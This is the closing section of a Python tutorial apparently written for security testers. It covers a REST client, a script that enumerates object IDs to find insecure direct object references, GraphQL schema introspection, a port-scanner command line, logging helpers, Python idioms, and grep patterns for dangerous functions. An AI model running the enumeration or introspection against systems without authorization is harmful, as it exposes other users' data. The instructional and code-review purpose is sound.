### REST API Interaction — Real World Patterns
```python
import requests
import json

class APIClient:
    """Generic REST API client with auth, error handling, rate limiting."""

    def __init__(self, base_url, api_key=None, token=None):
        self.base    = base_url.rstrip("/")
        self.session = requests.Session()
        self.session.headers["Content-Type"] = "application/json"
        self.session.headers["Accept"]       = "application/json"

        if api_key:
            self.session.headers["X-API-Key"] = api_key
        if token:
            self.session.headers["Authorization"] = f"Bearer {token}"

    def _request(self, method, endpoint, **kwargs):
        url = f"{self.base}/{endpoint.lstrip('/')}"
        try:
            resp = self.session.request(method, url, timeout=30, **kwargs)
            resp.raise_for_status()   # Raises exception for 4xx/5xx
            return resp.json() if resp.content else {}
        except requests.HTTPError as e:
            print(f"[!] HTTP Error: {e.response.status_code} — {url}")
            print(f"    Response: {e.response.text[:200]}")
            return None
        except requests.ConnectionError:
            print(f"[!] Cannot connect to {url}")
            return None
        except json.JSONDecodeError:
            print(f"[!] Invalid JSON response from {url}")
            return resp.text if resp else None

    def get(self, endpoint, params=None):
        return self._request("GET", endpoint, params=params)

    def post(self, endpoint, data):
        return self._request("POST", endpoint, json=data)

    def put(self, endpoint, data):
        return self._request("PUT", endpoint, json=data)

    def delete(self, endpoint):
        return self._request("DELETE", endpoint)


# ── IDOR Testing via API ──────────────────────────────────────────────────
def test_idor(client, endpoint_template, id_range=(1, 100)):
    """Test for IDOR by iterating over IDs."""
    print(f"[*] Testing IDOR: {endpoint_template}")
    found = []

    for obj_id in range(*id_range):
        endpoint = endpoint_template.format(id=obj_id)
        data = client.get(endpoint)
        if data:
            print(f"  [+] ID {obj_id}: {json.dumps(data)[:100]}")
            found.append((obj_id, data))

    return found

client = APIClient("http://api.target.com", token="eyJ...")
found = test_idor(client, "/api/users/{id}", (1, 200))


# ── GraphQL Enumeration ───────────────────────────────────────────────────
def graphql_introspect(url, headers=None):
    """Run GraphQL introspection to dump the entire schema."""
    query = """
    {
      __schema {
        types {
          name
          kind
          fields {
            name
            type { name kind ofType { name kind } }
            args { name type { name kind } }
          }
        }
      }
    }
    """
    resp = requests.post(url,
        json={"query": query},
        headers=headers or {},
        verify=False, timeout=10
    )
    return resp.json() if resp.ok else None

schema = graphql_introspect("http://target.com/graphql")
if schema:
    types = schema.get("data", {}).get("__schema", {}).get("types", [])
    for t in types:
        if not t["name"].startswith("__") and t.get("fields"):
            print(f"\nType: {t['name']}")
            for field in t["fields"]:
                print(f"  - {field['name']}")
```

---

## 15. ARGUMENT PARSING — PROFESSIONAL CLI TOOLS

```python
import argparse
import sys

def build_parser():
    parser = argparse.ArgumentParser(
        prog="mytool",
        description="Security assessment tool",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  %(prog)s -t 10.10.10.1 -p 1-1024 --threads 500
  %(prog)s -t 10.10.10.1 --full --output results.json
  %(prog)s -t 10.10.10.1 -p 80,443,8080 -v
        """
    )

    # Required arguments
    parser.add_argument("-t", "--target",
        required=True,
        help="Target IP address or hostname")

    # Optional with defaults
    parser.add_argument("-p", "--ports",
        default="1-1024",
        help="Port range: '1-1024' or '22,80,443' (default: 1-1024)")

    parser.add_argument("--threads",
        type=int,
        default=500,
        metavar="N",
        help="Number of threads (default: 500)")

    parser.add_argument("--timeout",
        type=float,
        default=1.0,
        help="Connection timeout in seconds (default: 1.0)")

    # Flags (True/False)
    parser.add_argument("-v", "--verbose",
        action="store_true",
        help="Show all ports including closed ones")

    parser.add_argument("--full",
        action="store_true",
        help="Scan all 65535 ports (overrides -p)")

    # Choice from list
    parser.add_argument("--format",
        choices=["text", "json", "csv"],
        default="text",
        help="Output format (default: text)")

    # Optional output file
    parser.add_argument("-o", "--output",
        metavar="FILE",
        help="Save results to file")

    # Proxy support
    parser.add_argument("--proxy",
        metavar="URL",
        help="Proxy URL: http://127.0.0.1:8080")

    return parser


def main():
    parser = build_parser()
    args   = parser.parse_args()

    # Validate input
    if args.full:
        port_range = "1-65535"
    else:
        port_range = args.ports

    print(f"[*] Target:  {args.target}")
    print(f"[*] Ports:   {port_range}")
    print(f"[*] Threads: {args.threads}")
    print(f"[*] Verbose: {args.verbose}")
    print(f"[*] Format:  {args.format}")

if __name__ == "__main__":
    main()
```

---

## 16. LOGGING — PROFESSIONAL OUTPUT & REPORTING

```python
import logging
import sys
from datetime import datetime

def setup_logger(name="tool", verbose=False, logfile=None):
    """Set up a logger with console + optional file output."""
    logger = logging.getLogger(name)
    logger.setLevel(logging.DEBUG if verbose else logging.INFO)

    # Console handler
    console = logging.StreamHandler(sys.stdout)
    console.setLevel(logging.DEBUG if verbose else logging.INFO)
    console.setFormatter(logging.Formatter("%(message)s"))

    logger.addHandler(console)

    # File handler (if specified)
    if logfile:
        file_handler = logging.FileHandler(logfile)
        file_handler.setLevel(logging.DEBUG)
        file_handler.setFormatter(
            logging.Formatter("%(asctime)s [%(levelname)s] %(message)s")
        )
        logger.addHandler(file_handler)

    return logger

log = setup_logger(verbose=True, logfile="scan.log")

# Custom log levels for security output
def info(msg):    log.info(f"[*] {msg}")
def success(msg): log.info(f"[+] {msg}")
def warning(msg): log.warning(f"[!] {msg}")
def error(msg):   log.error(f"[-] {msg}")
def debug(msg):   log.debug(f"[~] {msg}")

info("Starting scan against 10.10.10.1")
success("Port 445 open — SMB service detected")
warning("Authentication failure: admin:password123")
error("Connection timed out after 5 attempts")
debug("Sending payload: b'\\x41\\x41\\x41'")
```

---

## 17. ADVANCED PATTERNS & TRICKS

### Walrus Operator := (Python 3.8+)
```python
import socket

# Without walrus:
sock = socket.socket()
data = sock.recv(1024)
if data:
    print(f"Received {len(data)} bytes")

# With walrus — assign AND test in one line:
with socket.socket() as s:
    s.connect(("10.0.0.1", 80))
    s.sendall(b"GET / HTTP/1.0\r\n\r\n")
    while chunk := s.recv(4096):   # assign AND check in one step
        print(chunk.decode(errors="replace"))
```

### Unpacking Tricks
```python
# Unpack first and rest
first, *rest = [22, 80, 443, 8080, 8443]
print(first)   # 22
print(rest)    # [80, 443, 8080, 8443]

# Unpack middle
*start, last = [22, 80, 443, 8080, 8443]
print(last)    # 8443

# Swap without temp
a, b = "host1", "host2"
a, b = b, a

# Unpack dict items
for port, (service, version) in {80: ("http", "Apache"), 443: ("https", "nginx")}.items():
    print(f"{port} → {service} {version}")
```

### Functional Patterns
```python
# map + filter + zip pipeline
ports    = [21, 22, 80, 443, 8080]
services = ["ftp", "ssh", "http", "https", "http-alt"]

# Combine ports and services
combined = dict(zip(ports, services))   # {21: 'ftp', 22: 'ssh', ...}

# Filter only HTTP-related
http = dict(filter(lambda x: "http" in x[1], combined.items()))

# Transform
port_strings = list(map(lambda p: f"{p[0]}/{p[1]}", combined.items()))
# ['21/ftp', '22/ssh', '80/http', ...]

# all() / any() — smart boolean checks
results = {80: True, 443: True, 22: False, 445: True}
print(all(results.values()))           # False — not all open
print(any(results.values()))           # True  — at least one open
print(sum(results.values()))           # 3     — count of True
```

---

## 18. QUICK REFERENCE CARD

### OOP Quick Reference
```python
class MyClass(ParentClass):
    class_var = "shared"                    # class variable

    def __init__(self, value):             # constructor
        self.value = value                 # instance variable

    def method(self):          return self.value   # instance method
    @classmethod
    def from_x(cls, x):       return cls(x)       # class method
    @staticmethod
    def utility():             return "no self"    # static method
    @property
    def computed(self):        return self.value*2 # property getter

    def __str__(self):         return f"MyClass({self.value})"
    def __repr__(self):        return f"MyClass(value={self.value!r})"
    def __len__(self):         return len(str(self.value))
    def __contains__(self, x): return x in str(self.value)
    def __eq__(self, other):   return self.value == other.value
```

### Threading Quick Reference
```python
from concurrent.futures import ThreadPoolExecutor, as_completed
import threading

lock  = threading.Lock()
event = threading.Event()
q     = queue.Queue()

# Thread pool (recommended)
with ThreadPoolExecutor(max_workers=50) as ex:
    futures = [ex.submit(func, arg) for arg in args]
    for f in as_completed(futures):
        result = f.result()

# Thread-safe write
with lock:
    shared_list.append(item)
```

### Decorator Quick Reference
```python
import functools

def my_decorator(func):
    @functools.wraps(func)
    def wrapper(*args, **kwargs):
        # before
        result = func(*args, **kwargs)
        # after
        return result
    return wrapper

def with_args(arg1, arg2):      # parameterized
    def decorator(func):
        @functools.wraps(func)
        def wrapper(*args, **kwargs):
            return func(*args, **kwargs)
        return wrapper
    return decorator
```

### Regex Quick Reference
```python
import re
pattern = re.compile(r"...", re.IGNORECASE | re.MULTILINE)
m = pattern.search(text)      # first match
m.group(0)    # full match
m.group(1)    # first capture group
m.start()     # start index
pattern.findall(text)         # all matches
pattern.finditer(text)        # match objects
pattern.sub("replace", text)  # replace
pattern.split(text)           # split

# Common flags
re.IGNORECASE  # case insensitive
re.MULTILINE   # ^ and $ match line start/end
re.DOTALL      # . matches newlines too
re.VERBOSE     # allow comments in pattern
```

### Dangerous Functions — Quick Grep Patterns
```bash
# Find vulnerabilities in Python source code
grep -rn "eval\s*("                    . --include="*.py"
grep -rn "exec\s*("                    . --include="*.py"
grep -rn "os\.system\s*("             . --include="*.py"
grep -rn "shell\s*=\s*True"           . --include="*.py"
grep -rn "pickle\.loads\s*("          . --include="*.py"
grep -rn "yaml\.load\s*("             . --include="*.py"   # should be safe_load
grep -rn "open\s*(.+input\|request"   . --include="*.py"   # user-controlled path
grep -rn "\.format\s*(\|f\""          . --include="*.py"   # possible format string
grep -rn "SELECT.*+.*\|INSERT.*+\|UPDATE.*+" . --include="*.py"  # SQLi
```

---

> **You've covered:** OOP, decorators, generators, context managers, threading, low-level sockets, HTTP automation, subprocess control, regex, cryptography, dangerous patterns, real tool building, APIs, argument parsing, and logging.
>
> **Next steps:**
> - Build and break your own tools
> - Read source code of: `impacket`, `requests`, `scapy`
> - Take one existing PoC exploit and fully understand + modify it
> - Practice code review — find the bugs before attackers do

*Python Advanced — Security Professional Edition v1.0*  
*Cross-reference: Python_Basics.md | tool_commands.md*
